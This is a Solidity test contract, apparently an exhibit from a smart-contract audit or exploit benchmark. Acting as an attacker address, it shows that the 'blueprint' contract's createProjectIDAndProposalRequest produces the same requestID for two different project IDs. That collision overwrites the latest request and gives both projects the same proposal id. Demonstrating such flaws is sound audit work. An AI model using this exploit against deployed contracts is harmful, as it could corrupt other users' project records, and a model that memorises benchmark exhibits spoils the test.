// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _victim(attacker);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // createAgentWithToken with the same projectId twice is blocked by the
        // newProject modifier (projects[projectId].id != 0), so the closest
        // reachable collision is proposalRequest, whose requestID omits
        // projectId and serverURL entirely.
        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");
        string memory param = "base64RecParam";
        string memory url = "https://server";

        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, param, url);

        vm.prank(attacker);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, param, url);

        assertEq(req1, req2, "requestID should collide across projects");
        assertEq(blueprint.getLatestProposalRequestID(attacker), req1, "latest overwritten");

        (, bytes32 prop1,) = blueprint.getProjectInfo(pid1);
        (, bytes32 prop2,) = blueprint.getProjectInfo(pid2);
        assertEq(prop1, req1, "pid1 proposal id");
        assertEq(prop2, req1, "pid2 proposal id collides");
    }
}
